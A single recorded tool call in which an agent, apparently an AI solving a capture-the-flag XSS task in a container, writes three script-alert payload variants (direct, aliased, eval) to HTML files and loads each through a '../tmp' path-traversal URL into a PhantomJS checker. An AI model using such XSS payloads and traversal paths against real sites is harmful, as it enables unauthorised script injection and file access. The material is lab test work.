# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"docker exec dade169d72f9 sh -c \"printf '\u003chtml\u003e\u003cbody\u003e\u003cscript\u003ewindow.alert(\\\"XSS\\\")\u003c/script\u003e\u003c/body\u003e\u003c/html\u003e' \u003e /tmp/t6.html; printf '\u003chtml\u003e\u003cbody\u003e\u003cscript\u003evar a=window.alert; a(\\\"XSS\\\")\u003c/script\u003e\u003c/body\u003e\u003c/html\u003e' \u003e /tmp/t7.html; printf '\u003chtml\u003e\u003cbody\u003e\u003cscript\u003eeval(\\\"alert(\\\\\\\"XSS\\\\\\\")\\\")\u003c/script\u003e\u003c/body\u003e\u003c/html\u003e' \u003e /tmp/t8.html; for f in t6 t7 t8; do echo ==$f==; echo http://localhost:5000/../tmp/$f.html | timeout 8 phantomjs check.js; done\""},"identifier":"test_alert_variants"}
```

